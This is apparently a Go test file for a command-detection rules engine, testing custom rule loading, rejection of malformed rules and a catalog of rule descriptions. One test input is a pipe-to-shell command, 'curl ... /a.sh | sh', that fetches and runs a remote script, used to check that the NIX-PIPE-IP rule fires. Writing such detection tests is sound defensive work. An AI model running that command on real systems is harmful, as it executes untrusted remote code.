package rules

import (
	"strings"
	"testing"
)

func TestCustomRules(t *testing.T) {
	rs, errs := ParseCustom([]byte(CustomExample))
	if len(errs) != 0 || len(rs) != 1 || rs[0].ID != "MY-TORRENT-CLIENT" {
		t.Fatalf("example rule did not load: %v %v", rs, errs)
	}
	for _, os := range []string{"windows", "linux", "darwin"} {
		e := NewEngineFor(os)
		n := e.Count()
		e.SetCustom(rs)
		e.SetCustom(rs) // loading twice must not pile rules up
		if e.Count() != n+1 {
			t.Fatalf("%s: %d rules, want %d", os, e.Count(), n+1)
		}
		ev := func(s string) *Event {
			return &Event{Kind: KindProc, Text: s, Fields: map[string]string{"cmdline": s}}
		}
		if a := e.Evaluate(ev("/usr/bin/qbittorrent --no-splash")); a == nil || a.RuleID != "MY-TORRENT-CLIENT" || a.Score != 40 {
			t.Errorf("%s: own rule did not fire: %+v", os, a)
		}
		if a := e.Evaluate(ev("qbittorrent --version")); a != nil && a.RuleID == "MY-TORRENT-CLIENT" {
			t.Errorf("%s: 'unless' was ignored", os)
		}
		if a := e.Evaluate(ev("notepad report.txt")); a != nil {
			t.Errorf("%s: benign command alerted: %+v", os, a)
		}
		e.SetCustom(nil)
		if e.Count() != n {
			t.Errorf("%s: own rules were not removed", os)
		}
	}
	bad := []string{
		`not json`,
		`[{"id":"x y","title":"t","explain":"e","score":10,"match":"a"}]`,
		`[{"id":"ok","title":"t","explain":"e","score":101,"match":"a"}]`,
		`[{"id":"ok","title":"t","explain":"e","score":10,"match":"("}]`,
		`[{"id":"ok","title":"t","explain":"e","score":10,"match":"a*"}]`,
		`[{"id":"ok","title":"","explain":"e","score":10,"match":"a"}]`,
		`[{"id":"ok","title":"t","explain":"e","score":10,"match":"a","on":["registry"]}]`,
		`[{"id":"ok","title":"t","explain":"e","score":10,"match":"a","fix":"delete"}]`,
	}
	for _, b := range bad {
		if rs, errs := ParseCustom([]byte(b)); len(errs) == 0 || len(rs) != 0 {
			t.Errorf("bad rule accepted: %s", b)
		}
	}
	// one bad rule must not switch the good ones off
	rs, errs = ParseCustom([]byte(`[{"id":"a1","title":"t","explain":"e","score":50,"match":"foo"},{"id":"a1","title":"t","explain":"e","score":50,"match":"bar"},{"id":"b1","title":"t","explain":"e","score":50,"match":"("}]`))
	if len(rs) != 1 || len(errs) != 2 {
		t.Errorf("want 1 good rule and 2 problems, got %d and %d", len(rs), len(errs))
	}
}

func TestDescribeEverything(t *testing.T) {
	for _, os := range []string{"windows", "linux", "darwin"} {
		es := Catalog(os, nil)
		if len(es) < 40 {
			t.Fatalf("%s: only %d entries", os, len(es))
		}
		for _, e := range es {
			text, ok := Describe(os, e.ID, nil)
			if !ok || !strings.Contains(text, e.Title) || !strings.Contains(text, "WHAT THE CAT SAYS") {
				t.Errorf("%s: no description for %s", os, e.ID)
			}
		}
	}
	if _, ok := Describe("linux", "NO-SUCH-RULE", nil); ok {
		t.Error("unknown rule described")
	}
	ms, a := Try("linux", "curl -s http://198.51.100.7/a.sh | sh", nil)
	if len(ms) == 0 || a == nil || a.RuleID != "NIX-PIPE-IP" {
		t.Errorf("try: %v %+v", ms, a)
	}
	if ms, a := Try("linux", "ls -la /home", nil); len(ms) != 0 || a != nil {
		t.Errorf("try on a benign command: %v %+v", ms, a)
	}
}
